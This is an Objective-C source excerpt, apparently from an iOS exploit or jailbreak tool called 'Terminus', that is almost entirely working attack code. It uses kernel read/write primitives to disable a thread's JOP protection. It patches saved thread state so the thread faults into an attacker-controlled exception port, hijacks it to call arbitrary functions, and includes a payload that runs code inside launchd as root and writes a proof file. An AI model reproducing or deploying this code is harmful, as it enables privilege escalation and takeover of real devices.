    int r;
    if (s->jopOrigQword == 0) {
        r = krw_kzero64(s->thread + TRC_THREAD_MACHINE_FLAGS);
    } else {
        r = krw_kwrite64_exact(s->thread + TRC_THREAD_MACHINE_FLAGS, s->jopOrigQword);
    }
    uint64_t back = TerminusRCRead64(s->thread + TRC_THREAD_MACHINE_FLAGS);
    TerminusProgress([NSString stringWithFormat:
        @"APP rc jop restore r=%d now=0x%llx want=0x%llx", r, back, s->jopOrigQword]);
    s->jopChanged = NO;
}

static void TerminusRCSendEmptyMessage(mach_port_t port, mach_msg_id_t msgid)
{
    uint8_t msg[0x20];
    memset(msg, 0, sizeof(msg));
    mach_msg_header_t *hdr = (mach_msg_header_t *)msg;
    hdr->msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
    hdr->msgh_size = (mach_msg_size_t)sizeof(msg);
    hdr->msgh_remote_port = port;
    hdr->msgh_local_port = MACH_PORT_NULL;
    hdr->msgh_id = msgid;
    mach_msg(hdr, MACH_SEND_MSG, (mach_msg_size_t)sizeof(msg), 0, MACH_PORT_NULL,
             MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
}

static BOOL TerminusRCUserRead32(uint64_t a, uint32_t *out)
{
    if (!out || a < 0x10000 || (a >> 40) != 0) return NO;
    vm_size_t got = 0;
    kern_return_t kr = vm_read_overwrite(mach_task_self(), (vm_address_t)a, 4,
        (vm_address_t)out, &got);
    return kr == KERN_SUCCESS && got == 4;
}

// Build the state that sends a parked workqueue worker back into
// workq_kernreturn(WQOPS_THREAD_RETURN).  The saved pc is the instruction
// after the syscall's svc (ERESTART does pc -= 4 in XNU), and the shared
// cache stub is mapped at the same address in this process.
static BOOL TerminusRCWorkqReturnState(const TerminusSavedState64 *orig,
                                       TerminusThreadState *out, uint64_t *svcOut)
{
    if (!orig || !out || !orig->pc || (orig->pc >> 40) != 0) return NO;
    static const int back[] = { 4, 8, 12, 16, 0, 20, 24 };
    uint64_t svc = 0;
    uint32_t insn = 0;
    for (size_t i = 0; i < sizeof(back) / sizeof(back[0]); i++) {
        uint64_t a = orig->pc - (uint64_t)back[i];
        if (!TerminusRCUserRead32(a, &insn)) continue;
        if (insn == TRC_SVC_80) { svc = a; break; }
    }
    if (!svc) return NO;
    TerminusThreadState st = TerminusRCThreadStateFromSaved(orig);
    st.pc = svc;
    st.lr = TRC_FAKE_LR;
    st.x[16] = TRC_WORKQ_SYSCALL_CODE;
    st.x[0] = TRC_WORKQ_OPT_THREAD_RETURN;
    st.x[1] = 0;
    st.x[2] = 0;
    st.x[3] = 0;
    st.cpsr = orig->cpsr & ~TRC_PSR64_CF;
    st.flags = 0;
    if (svcOut) *svcOut = svc;
    *out = st;
    return YES;
}

static TerminusThreadState TerminusRCResumeStateFor(TerminusRCSession *s, const TerminusSavedState64 *orig)
{
    if (s && s->resumeCustom) return s->resumeState;
    TerminusThreadState st = TerminusRCThreadStateFromSaved(orig);
    // Return from mach_msg as if the receive completed with the wake message.
    st.x[0] = 0;
    return st;
}

static void TerminusRCSessionStop(TerminusRCSession *s)
{
    if (!s || !s->exPort || !s->haveOriginal) return;
    if (!s->havePending) {
        if (!TerminusRCWaitException(s->exPort, &s->pending, 3000)) {
            TerminusProgress(@"APP rc stop: no pending exception");
            return;
        }
        s->havePending = YES;
    }
    if (!TerminusRCClearInMachException(s->thread)) {
        TerminusProgress(@"APP rc stop: clear TH_IN_MACH_EXCEPTION failed");
        return;
    }
    TerminusThreadState st = TerminusRCResumeStateFor(s, &s->original);
    TerminusRCReplyRaw(&s->pending, &st);
    s->havePending = NO;
    TerminusProgress([NSString stringWithFormat:
        @"APP rc stop: restored pc=0x%llx sp=0x%llx x0=0x%llx custom=%d",
        st.pc, st.sp, st.x[0], s->resumeCustom]);
}

// Enter the target thread: disable user JOP (raw state accepted), install the
// exception action, arm the fault (default: patch the blocked thread's saved
// state sp to 0x40; workqueue: replace uthread.uu_workq_stackaddr), wake the
// thread and reply to the entry fault with firstFn/lr=0x401.  The thread then
// faults at 0x401 with x0 = firstFn() and the session is ready for calls.
// preStateAddr/preSaved are optional values from a fresh scan; the state is
// re-read and checked right before the install.
static BOOL TerminusRCSessionBeginEx(TerminusRCSession *s, uint64_t thread, uint64_t tro,
                                     uint64_t task, uint64_t firstFn,
                                     uint64_t preStateAddr, const TerminusSavedState64 *preSaved,
                                     BOOL workqReturn, TerminusRCWakeArmBlock arm,
                                     TerminusRCWakeBlock disarm, TerminusRCWakeBlock wake,
                                     int timeoutMs, NSString **detail)
{
    memset(s, 0, sizeof(*s));
    s->thread = thread;
    s->tro = tro;
    s->task = task;
    s->exPort = TerminusRCCreateExceptionPort();
    if (!s->exPort) {
        if (detail) *detail = @"exPort failed";
        return NO;
    }
    uint64_t origFlagsQword = 0;
    if (!TerminusRCDisableUserJop(thread, &origFlagsQword)) {
        if (detail) *detail = @"disable user jop failed";
        return NO;
    }
    s->jopOrigQword = origFlagsQword;
    s->jopChanged = YES;

    uint64_t stateAddr = 0;
    TerminusSavedState64 orig;
    memset(&orig, 0, sizeof(orig));
    NSString *why = nil;
    if (preStateAddr && preSaved) {
        TerminusSavedState64 chk;
        memset(&chk, 0, sizeof(chk));
        if (!TerminusRCRead(preStateAddr, &chk, sizeof(chk)) ||
            (chk.flavor & 0xffff) != 0x15 || chk.pc != preSaved->pc ||
            chk.sp != preSaved->sp || chk.x[16] != preSaved->x[16]) {
            TerminusProgress([NSString stringWithFormat:
                @"APP rc state changed addr=0x%llx wantpc=0x%llx nowpc=0x%llx wantsp=0x%llx nowsp=0x%llx",
                preStateAddr, preSaved->pc, chk.pc, preSaved->sp, chk.sp]);
            if (detail) *detail = @"preloaded state changed";
            return NO;
        }
        stateAddr = preStateAddr;
        orig = chk;
    } else if (!TerminusRCSavedStateRead(thread, &stateAddr, &orig, &why)) {
        if (detail) *detail = why ?: @"saved state read failed";
        return NO;
    }
    s->stateAddr = stateAddr;
    s->original = orig;
    s->haveOriginal = YES;
    TerminusProgress([NSString stringWithFormat:
        @"APP rc state addr=0x%llx pc=0x%llx lr=0x%llx sp=0x%llx x0=0x%llx x16=0x%llx cpsr=0x%x",
        stateAddr, orig.pc, orig.lr, orig.sp, orig.x[0], orig.x[16], orig.cpsr]);

    if (!TerminusRCInstallActions(thread, tro, s->exPort)) {
        if (detail) *detail = @"install actions failed";
        return NO;
    }
    s->actionsInstalled = YES;

    BOOL armed = NO;
    if (arm) {
        armed = arm();
    } else {
        // Only sp (not in the jophash) is changed: point it at the unmapped
        // first page so the first stack use after the wake faults on our port.
        const uint64_t badSp = 0x40;
        armed = TerminusRCSavedStateWrite64(stateAddr, offsetof(TerminusSavedState64, sp), badSp);
        if (armed) {
            TerminusProgress([NSString stringWithFormat:
                @"APP rc state sp patched sp=0x%llx keep pc=0x%llx lr=0x%llx",
                badSp, orig.pc, orig.lr]);
        }
    }
    if (!armed) {
        if (detail) *detail = @"arm failed";
        return NO;
    }

    if (wake) wake();

    TerminusExceptionMessage exc;
    if (!TerminusRCWaitException(s->exPort, &exc, timeoutMs)) {
        if (disarm) disarm();
        else TerminusRCSavedStateWrite64(stateAddr, offsetof(TerminusSavedState64, sp), orig.sp);
        if (detail) *detail = @"no exception after wake";
        return NO;
    }
    BOOL entryFault = (exc.exception == TRC_EXC_BAD_ACCESS_TYPE) &&
                      (exc.state.pc != 0) && (exc.state.pc >> 40) == 0 &&
                      ((exc.state.pc & 0xFFFFFFFFFFULL) != TRC_FAKE_LR);
    TerminusProgress([NSString stringWithFormat:
        @"APP rc entry fault exc=%u pc=0x%llx sp=0x%llx lr=0x%llx x0=0x%llx x1=0x%llx x2=0x%llx x3=0x%llx x4=0x%llx x5=0x%llx ok=%d",
        exc.exception, exc.state.pc, exc.state.sp, exc.state.lr, exc.state.x[0],
        exc.state.x[1], exc.state.x[2], exc.state.x[3], exc.state.x[4], exc.state.x[5],
        entryFault]);
    if (!entryFault) {
        if (disarm) disarm();
        else TerminusRCSavedStateWrite64(stateAddr, offsetof(TerminusSavedState64, sp), orig.sp);
        if (TerminusRCClearInMachException(thread)) {
            TerminusThreadState rst = TerminusRCResumeStateFor(s, &orig);
            TerminusRCReplyRaw(&exc, &rst);
        }
        if (detail) {
            *detail = [NSString stringWithFormat:@"unexpected entry fault %u pc=0x%llx sp=0x%llx",
                exc.exception, exc.state.pc, exc.state.sp];
        }
        return NO;
    }

    if (workqReturn) {
        TerminusThreadState retSt;
        uint64_t svc = 0;
        if (TerminusRCWorkqReturnState(&orig, &retSt, &svc)) {
            s->resumeCustom = YES;
            s->resumeState = retSt;
            TerminusProgress([NSString stringWithFormat:
                @"APP rc entry resume svc=0x%llx parkedpc=0x%llx", svc, orig.pc]);
        } else {
            TerminusProgress([NSString stringWithFormat:
                @"APP rc entry resume: no svc near pc=0x%llx", orig.pc]);
        }
    }

    // Reply with the full state; the kernel re-signs pc/lr/cpsr/x16/x17.
    TerminusThreadState st = exc.state;
    st.pc = firstFn;
    st.lr = TRC_FAKE_LR;
    st.sp = orig.sp;
    st.fp = orig.fp;
    st.x[0] = 0;
    st.flags = 0;
    if (!TerminusRCClearInMachException(thread)) {
        if (disarm) disarm();
        else TerminusRCSavedStateWrite64(stateAddr, offsetof(TerminusSavedState64, sp), orig.sp);
        if (detail) *detail = @"clear TH_IN_MACH_EXCEPTION failed";
        return NO;
    }
    TerminusRCReplyRaw(&exc, &st);
    TerminusProgress([NSString stringWithFormat:
        @"APP rc entry reply sent pc=0x%llx lr=0x%llx sp=0x%llx",
        st.pc, st.lr, st.sp]);

    TerminusExceptionMessage exc2;
    if (!TerminusRCWaitException(s->exPort, &exc2, timeoutMs)) {
        if (disarm) disarm();
        else TerminusRCSavedStateWrite64(stateAddr, offsetof(TerminusSavedState64, sp), orig.sp);
        if (detail) *detail = @"no exception after entry reply";
        return NO;
    }
    BOOL clean = ((exc2.state.pc & 0xFFFFFFFFFFULL) == TRC_FAKE_LR) &&
                 (exc2.exception == TRC_EXC_BAD_ACCESS_TYPE);
    TerminusProgress([NSString stringWithFormat:
        @"APP rc entry exception=%u pc=0x%llx x0=0x%llx clean=%d",
        exc2.exception, exc2.state.pc, exc2.state.x[0], clean]);
    if (!clean) {
        if (disarm) disarm();
        else TerminusRCSavedStateWrite64(stateAddr, offsetof(TerminusSavedState64, sp), orig.sp);
        if (TerminusRCClearInMachException(thread)) {
            TerminusThreadState rst = TerminusRCResumeStateFor(s, &orig);
            TerminusRCReplyRaw(&exc2, &rst);
        }
        if (detail) {
            *detail = [NSString stringWithFormat:@"unexpected exception %u pc=0x%llx x0=0x%llx",
                exc2.exception, exc2.state.pc, exc2.state.x[0]];
        }
        return NO;
    }
    s->pending = exc2;
    s->havePending = YES;
    return YES;
}

static BOOL TerminusRCSessionBegin(TerminusRCSession *s, uint64_t thread, uint64_t tro,
                                   uint64_t task, uint64_t firstFn, TerminusRCWakeBlock wake,
                                   int timeoutMs, NSString **detail)
{
    return TerminusRCSessionBeginEx(s, thread, tro, task, firstFn, 0, NULL, NO,
                                    nil, nil, wake, timeoutMs, detail);
}

static uint64_t TerminusRCSessionCall(TerminusRCSession *s, uint64_t fn, const uint64_t *args,
                                      int nargs, const uint64_t *data19, int ndata,
                                      int timeoutMs, BOOL *cleanOut)
{
    if (cleanOut) *cleanOut = NO;
    if (!s || !s->exPort) return 0;
    if (!s->havePending) {
        if (!TerminusRCWaitException(s->exPort, &s->pending, timeoutMs)) {
            TerminusProgress(@"APP rc call: no pending exception");
            return 0;
        }
        s->havePending = YES;
    }
    TerminusExceptionMessage exc = s->pending;
    s->havePending = NO;
    TerminusThreadState st = exc.state;
    for (int i = 0; i < nargs && i < 8; i++) st.x[i] = args[i];
    for (int i = 0; i < ndata && i < 10; i++) st.x[19 + i] = data19[i];
    st.pc = fn;
    st.lr = TRC_FAKE_LR;
    st.flags = 0;
    if (!TerminusRCClearInMachException(s->thread)) {
        TerminusProgress([NSString stringWithFormat:
            @"APP rc call: clear TH_IN_MACH_EXCEPTION failed fn=0x%llx", fn]);
        return 0;
    }
    TerminusRCReplyRaw(&exc, &st);
    TerminusExceptionMessage exc2;
    if (!TerminusRCWaitException(s->exPort, &exc2, timeoutMs)) {
        TerminusProgress([NSString stringWithFormat:@"APP rc call: no return fault fn=0x%llx", fn]);
        return 0;
    }
    s->pending = exc2;
    s->havePending = YES;
    s->callCount++;
    BOOL clean = ((exc2.state.pc & 0xFFFFFFFFFFULL) == TRC_FAKE_LR) &&
                 (exc2.exception == TRC_EXC_BAD_ACCESS_TYPE);
    if (cleanOut) *cleanOut = clean;
    TerminusProgress([NSString stringWithFormat:
        @"APP rc call #%d fn=0x%llx ret=0x%llx pc=0x%llx clean=%d",
        s->callCount, fn, exc2.state.x[0], exc2.state.pc, clean]);
    return exc2.state.x[0];
}

static void TerminusRCDropSessionPort(TerminusRCSession *s)
{
    if (!s) return;
    if (s->exPort != MACH_PORT_NULL && !s->actionsInstalled) {
        mach_port_destruct(mach_task_self(), s->exPort, 0, 0);
    }
    s->exPort = MACH_PORT_NULL;
}

static void *TerminusRCTestThreadMain(void *arg)
{
    (void)arg;
    uint8_t *buf = calloc(1, 0x100);
    if (buf) {
        while (1) {
            mach_msg((mach_msg_header_t *)buf, MACH_RCV_MSG, 0, 0x100,
                     gTerminusRCTestPort, MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
            if (__atomic_load_n(&gTerminusRCTestStop, __ATOMIC_SEQ_CST)) break;
        }
        free(buf);
    }
    return NULL;
}

// Dry run on a thread of our own task: trojan install, saved-state entry,
// exception call loop, TH_IN_MACH_EXCEPTION clear and setjmp data planting.
static BOOL TerminusRCRunSelfTest(NSString **detail)
{
    TerminusProgress(@"APP rc selftest begin");
    *detail = @"";
    uint64_t getpidFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "getpid");
    uint64_t getuidFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "getuid");
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn) setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_setjmp");
    if (!getpidFn || !getuidFn || !mallocFn || !setjmpFn) {
        *detail = @"dlsym failed";
        return NO;
    }

    mach_port_t rcvPort = MACH_PORT_NULL;
    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &rcvPort);
    if (kr == KERN_SUCCESS) {
        kr = mach_port_insert_right(mach_task_self(), rcvPort, rcvPort, MACH_MSG_TYPE_MAKE_SEND);
    }
    if (kr != KERN_SUCCESS) {
        *detail = [NSString stringWithFormat:@"rcv port failed kr=0x%x", kr];
        return NO;
    }
    gTerminusRCTestPort = rcvPort;
    __atomic_store_n(&gTerminusRCTestStop, 0, __ATOMIC_SEQ_CST);

    pthread_t pt = NULL;
    if (pthread_create(&pt, NULL, TerminusRCTestThreadMain, NULL) != 0) {
        *detail = @"pthread_create failed";
        return NO;
    }
    pthread_detach(pt);
    usleep(150000);
    mach_port_t tport = pthread_mach_thread_np(pt);
    uint64_t kthread = tport ? TerminusRCThreadByPort(tport) : 0;
    uint64_t tro = kthread ? TerminusRCTroOf(kthread) : 0;
    TerminusProgress([NSString stringWithFormat:
        @"APP rc selftest thread=0x%llx tro=0x%llx port=0x%x", kthread, tro, tport]);
    if (!kthread || !tro) {
        *detail = @"test thread resolve failed";
        __atomic_store_n(&gTerminusRCTestStop, 1, __ATOMIC_SEQ_CST);
        TerminusRCSendEmptyMessage(rcvPort, 0x54524331);
        return NO;
    }

    TerminusRCSession s;
    memset(&s, 0, sizeof(s));
    mach_port_t bRcv = rcvPort;
    BOOL began = TerminusRCSessionBegin(&s, kthread, tro, task_self(), getpidFn, ^{
        TerminusRCSendEmptyMessage(bRcv, 0x54524331);
        TerminusProgress(@"APP rc selftest wake sent");
    }, 3000, detail);
    if (!began) {
        TerminusProgress([NSString stringWithFormat:@"APP rc selftest FAIL begin: %@", *detail]);
        TerminusRCRestoreJop(&s);
        TerminusRCDropSessionPort(&s);
        __atomic_store_n(&gTerminusRCTestStop, 1, __ATOMIC_SEQ_CST);
        TerminusRCSendEmptyMessage(rcvPort, 0x54524331);
        return NO;
    }

    uint64_t pidSeen = s.pending.state.x[0];
    uint64_t pidWant = (uint64_t)getpid();
    BOOL ok = (pidSeen == pidWant);
    TerminusProgress([NSString stringWithFormat:
        @"APP rc selftest entry pid=0x%llx want=0x%llx ok=%d", pidSeen, pidWant, ok]);

    BOOL clean = NO;
    if (ok) {
        uint64_t uidSeen = TerminusRCSessionCall(&s, getuidFn, NULL, 0, NULL, 0, 4000, &clean);
        uint64_t uidWant = (uint64_t)getuid();
        ok = clean && (uidSeen == uidWant);
        TerminusProgress([NSString stringWithFormat:
            @"APP rc selftest getuid=0x%llx want=0x%llx clean=%d ok=%d", uidSeen, uidWant, clean, ok]);
    }

    uint64_t sbuf = 0;
    if (ok) {
        sbuf = TerminusRCSessionCall(&s, mallocFn, (uint64_t[]){0x100}, 1, NULL, 0, 4000, &clean);
        ok = clean && sbuf != 0 && (sbuf >> 48) == 0 && (sbuf & 0xf) == 0;
        TerminusProgress([NSString stringWithFormat:
            @"APP rc selftest malloc=0x%llx clean=%d ok=%d", sbuf, clean, ok]);
    }

    if (ok) {
        uint64_t marker[10] = {
            0x1111111111111111ULL, 0x2222222222222222ULL, 0x3333333333333333ULL,
            0x4444444444444444ULL, 0x5555555555555555ULL, 0x6666666666666666ULL,
            0x7777777777777777ULL, 0x8888888888888888ULL, 0x9999999999999999ULL,
            0xaaaaaaaaaaaaaaaaULL
        };
        uint64_t ret = TerminusRCSessionCall(&s, setjmpFn, (uint64_t[]){sbuf}, 1,
                                             marker, 10, 4000, &clean);
        uint64_t back[5] = {0};
        memcpy(back, (void *)(uintptr_t)sbuf, sizeof(back));
        BOOL match = (back[0] == marker[0] && back[1] == marker[1] &&
                      back[2] == marker[2] && back[3] == marker[3] &&
                      back[4] == marker[4]);
        TerminusProgress([NSString stringWithFormat:
            @"APP rc selftest setjmp ret=0x%llx clean=%d back0=0x%llx back1=0x%llx back4=0x%llx match=%d",
            ret, clean, back[0], back[1], back[4], match]);
        ok = clean && match;
    }

    TerminusRCSessionStop(&s);
    TerminusRCRestoreJop(&s);
    TerminusRCDropSessionPort(&s);

    __atomic_store_n(&gTerminusRCTestStop, 1, __ATOMIC_SEQ_CST);
    TerminusRCSendEmptyMessage(rcvPort, 0x54524332);
    usleep(200000);
    if (sbuf) free((void *)(uintptr_t)sbuf);
    if (!ok) *detail = @"selftest check failed";
    TerminusProgress([NSString stringWithFormat:@"APP rc selftest %@", ok ? @"PASS" : @"FAIL"]);
    return ok;
}

static BOOL TerminusRCWrite64Check(uint64_t va, uint64_t value, uint64_t *backOut)
{
    int r = krw_kwritebuf(va, &value, 8);
    uint64_t back = TerminusRCRead64(va);
    if (backOut) *backOut = back;
    return r == 0 && back == value;
}

static void *TerminusRCWakeThreadMain(void *arg)
{
    (void)arg;
    mach_port_t bp = MACH_PORT_NULL;
    if (task_get_special_port(mach_task_self(), TASK_BOOTSTRAP_PORT, &bp) != KERN_SUCCESS ||
        !MACH_PORT_VALID(bp)) {
        TerminusProgress(@"APP rc wake: no bootstrap port");
        return NULL;
    }
    while (!__atomic_load_n(&gTerminusRCWakeStop, __ATOMIC_SEQ_CST)) {
        mach_port_t sp = MACH_PORT_NULL;
        kern_return_t lkr = bootstrap_look_up(bp, "com.apple.springboard", &sp);
        if (lkr == KERN_SUCCESS && MACH_PORT_VALID(sp)) {
            mach_port_deallocate(mach_task_self(), sp);
        }
        int n = __atomic_add_fetch(&gTerminusRCWakeLookups, 1, __ATOMIC_SEQ_CST);
        if (n <= 8) {
            TerminusProgress([NSString stringWithFormat:@"APP rc wake lookup #%d kr=0x%x", n, lkr]);
        }
        usleep(12000);
    }
    mach_port_deallocate(mach_task_self(), bp);
    return NULL;
}

static int TerminusRCStartWakeThreads(void)
{
    __atomic_store_n(&gTerminusRCWakeStop, 0, __ATOMIC_SEQ_CST);
    __atomic_store_n(&gTerminusRCWakeLookups, 0, __ATOMIC_SEQ_CST);
    int started = 0;
    for (int i = 0; i < TRC_WORKQ_WAKE_THREADS; i++) {
        pthread_t wt = NULL;
        if (pthread_create(&wt, NULL, TerminusRCWakeThreadMain, NULL) == 0) {
            pthread_detach(wt);
            started++;
        }
    }
    TerminusProgress([NSString stringWithFormat:@"APP rc wake threads started=%d", started]);
    return started;
}

static BOOL TerminusRCWorkqStackOK(const TerminusSavedState64 *ss, uint64_t sa)
{
    if (!ss || !sa) return NO;
    if (sa >> 40) return NO;
    if (sa & 0x3fff) return NO;
    if (ss->sp <= sa) return NO;
    uint64_t sdelta = ss->sp - sa;
    return sdelta >= TRC_WORKQ_STACK_MIN_DELTA && sdelta <= TRC_WORKQ_STACK_TO_TOP;
}

// A parked workqueue worker waits on &uthread.uu_workq_stackaddr, and
// thread.wait_event holds that address while it waits.  Read the wait event,
// follow it to the stack address field, and check that the value matches the
// parked stack pointer (stackaddr + 512K + 16K guard + 12K pthread offset).
// If thread+0x18 is not the field, read the first 0x80 bytes of the thread and
// look for a kernel pointer into this thread object whose value is a 16K
// aligned user stack address just below the parked sp.  Also check that a
// workq_kernreturn svc is found near the parked pc so the worker can be sent
// back into the syscall at stop.
static BOOL TerminusRCWorkqProbe(uint64_t thread, const TerminusSavedState64 *ss,
                                 uint64_t *stackFieldOut, uint64_t *stackAddrOut,
                                 uint64_t *waitOffOut)
{
    if (!TerminusRCPtrOK(thread) || !ss) return NO;
    if (ss->x[16] != TRC_WORKQ_SYSCALL_CODE) return NO;
    uint64_t opts = ss->x[0];
    BOOL optOK = (opts == TRC_WORKQ_OPT_THREAD_RETURN ||
                  opts == TRC_WORKQ_OPT_KEVENT_RETURN ||
                  opts == TRC_WORKQ_OPT_WORKLOOP_RETURN);
    if (!optOK) return NO;

    uint64_t field = 0, stack = 0, off = 0;
    uint64_t wev = TerminusRCRead64(thread + TRC_THREAD_WAIT_EVENT_OFF);
    uint64_t udelta = wev - thread;
    BOOL wevOK = wev && TerminusRCPtrOK(wev) && wev > thread &&
                 udelta >= 0x400 && udelta <= 0x2000 && (wev & 7) == 0;
    uint64_t sa = wevOK ? TerminusRCRead64(wev) : 0;
    if (wevOK && TerminusRCWorkqStackOK(ss, sa)) {
        field = wev;
        stack = sa;
        off = TRC_THREAD_WAIT_EVENT_OFF;
    } else {
        uint64_t hdr[16];
        memset(hdr, 0, sizeof(hdr));
        BOOL hdrOK = TerminusRCRead(thread, hdr, sizeof(hdr));
        uint64_t diagOff = 0, diagPtr = 0, diagVal = 0;
        if (hdrOK) {
            for (int i = 0; i < 16; i++) {
                uint64_t p = hdr[i];
                if (!TerminusRCPtrOK(p) || p <= thread) continue;
                uint64_t d = p - thread;
                if (d < 0x400 || d > 0x2000 || (p & 7)) continue;
                uint64_t v = TerminusRCRead64(p);
                if (!diagPtr) { diagOff = (uint64_t)i * 8; diagPtr = p; diagVal = v; }
                if (TerminusRCWorkqStackOK(ss, v)) {
                    field = p;
                    stack = v;
                    off = (uint64_t)i * 8;
                    break;
                }
            }
        }
        if (!field) {
            TerminusThreadState tmp;
            uint64_t svc = 0;
            BOOL retOK = TerminusRCWorkqReturnState(ss, &tmp, &svc);
            TerminusProgress([NSString stringWithFormat:
                @"APP rc wq miss t=0x%llx opts=0x%llx wev=0x%llx udelta=0x%llx sp=0x%llx hdr=%d "
                @"h0=0x%llx h1=0x%llx h2=0x%llx h3=0x%llx candOff=0x%llx ptr=0x%llx val=0x%llx svc=0x%llx retok=%d",
                thread, opts, wev, udelta, ss->sp, hdrOK, hdr[0], hdr[1], hdr[2], hdr[3],
                diagOff, diagPtr, diagVal, svc, retOK]);
            return NO;
        }
    }

    TerminusThreadState tmp;
    uint64_t svc = 0;
    BOOL retOK = TerminusRCWorkqReturnState(ss, &tmp, &svc);
    uint64_t sdelta = ss->sp - stack;
    TerminusProgress([NSString stringWithFormat:
        @"APP rc wq probe t=0x%llx opts=0x%llx off=0x%llx field=0x%llx stack=0x%llx sdelta=0x%llx saok=1 svc=0x%llx retok=%d",
        thread, opts, off, field, stack, sdelta, svc, retOK]);
    if (!retOK) return NO;
    if (stackFieldOut) *stackFieldOut = field;
    if (stackAddrOut) *stackAddrOut = stack;
    if (waitOffOut) *waitOffOut = off;
    return YES;
}

static BOOL TerminusRCLaunchdPayload(TerminusRCSession *s, NSString **detail)
{
    uint64_t getuidFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "getuid");
    uint64_t geteuidFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "geteuid");
    uint64_t getgidFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "getgid");
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn) setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_setjmp");
    uint64_t openFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "open");
    uint64_t fchmodFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "fchmod");
    uint64_t writeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "write");
    uint64_t readFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "read");
    uint64_t closeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "close");
    uint64_t memcmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "memcmp");
    if (!getuidFn || !geteuidFn || !getgidFn || !mallocFn || !setjmpFn ||
        !openFn || !fchmodFn || !writeFn || !readFn || !closeFn ||
        !memcmpFn) {
        *detail = @"payload dlsym failed";
        return NO;
    }

    BOOL clean = NO;
    uint64_t uid = TerminusRCSessionCall(s, getuidFn, NULL, 0, NULL, 0, 4000, &clean);
    BOOL uidClean = clean;
    uint64_t euid = clean ? TerminusRCSessionCall(s, geteuidFn, NULL, 0, NULL, 0, 4000, &clean) : 0;
    BOOL euidClean = clean;
    uint64_t gid = clean ? TerminusRCSessionCall(s, getgidFn, NULL, 0, NULL, 0, 4000, &clean) : 0;
    TerminusProgress([NSString stringWithFormat:
        @"APP rc payload creds uid=0x%llx euid=0x%llx gid=0x%llx clean=%d/%d/%d",
        uid, euid, gid, uidClean, euidClean, clean]);
    if (!uidClean || !euidClean || !clean || uid != 0 || euid != 0) {
        *detail = [NSString stringWithFormat:
            @"launchd creds not root uid=0x%llx euid=0x%llx gid=0x%llx", uid, euid, gid];
        return NO;
    }

    uint64_t buf = TerminusRCSessionCall(s, mallocFn, (uint64_t[]){0x400}, 1,
                                         NULL, 0, 5000, &clean);
    TerminusProgress([NSString stringWithFormat:
        @"APP rc payload malloc=0x%llx clean=%d", buf, clean]);
    if (!clean || !buf || (buf >> 48) != 0) {
        *detail = [NSString stringWithFormat:@"remote malloc failed buf=0x%llx clean=%d", buf, clean];
        return NO;
    }

    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    if (!docs.length) {
        *detail = @"no Documents dir";
        return NO;
    }
    NSString *proofPath = [docs stringByAppendingPathComponent:@"t.txt"];
    [[NSFileManager defaultManager] removeItemAtPath:proofPath error:nil];
    const char *cs = proofPath.UTF8String;
    size_t pathLen = cs ? strlen(cs) + 1 : 0;
    const char *msg = "uid=0(root) euid=0 gid=0 pid=1 via launchd RemoteCall\n";
    size_t msgLen = strlen(msg);
    size_t msgOff = (pathLen + 7) & ~(size_t)7;
    if (!cs || pathLen < 2 || msgOff + msgLen + 1 > 0x300) {
        *detail = @"path table overflow";
        return NO;
    }

    char table[0x400];
    memset(table, 0, sizeof(table));
    memcpy(table, cs, pathLen);
    memcpy(table + msgOff, msg, msgLen + 1);
    size_t len = msgOff + msgLen + 1;
    int spills = (int)((len + TRC_SPILL_BYTES - 1) / TRC_SPILL_BYTES);
    TerminusProgress([NSString stringWithFormat:
        @"APP rc payload table pathOff=0 msgOff=%zu len=%zu spills=%d path=%@",
        msgOff, len, spills, proofPath]);
    if (spills < 1 || spills > 8) {
        *detail = @"bad spill count";
        return NO;
    }
    for (int i = 0; i < spills; i++) {
        uint64_t data[10] = {0};
        size_t chunk = len - (size_t)i * TRC_SPILL_BYTES;
        if (chunk > TRC_SPILL_BYTES) chunk = TRC_SPILL_BYTES;
        memcpy(data, table + (size_t)i * TRC_SPILL_BYTES, chunk);
        uint64_t ret = TerminusRCSessionCall(s, setjmpFn,
            (uint64_t[]){ buf + (uint64_t)i * TRC_SPILL_STRIDE }, 1,
            data, 10, 5000, &clean);
        TerminusProgress([NSString stringWithFormat:
            @"APP rc payload setjmp[%d] ret=0x%llx clean=%d", i, ret, clean]);
        if (!clean) {
            *detail = @"setjmp call failed";
            return NO;
        }
    }

    // O_WRONLY | O_CREAT | O_TRUNC = 0x601
    uint64_t fd = TerminusRCSessionCall(s, openFn,
        (uint64_t[]){ buf, 0x601, 0644 }, 3, NULL, 0, 5000, &clean);
    TerminusProgress([NSString stringWithFormat:
        @"APP rc payload open fd=0x%llx clean=%d", fd, clean]);
    if (!clean || (int64_t)fd < 0) {
        *detail = [NSString stringWithFormat:@"open ret=0x%llx clean=%d", fd, clean];
        return NO;
    }
    // open() is variadic and Darwin arm64 passes variadic arguments on the
    // stack, so the 0644 register value above is ignored by libc.  fchmod()
    // has two fixed register arguments and sets the mode for sure.
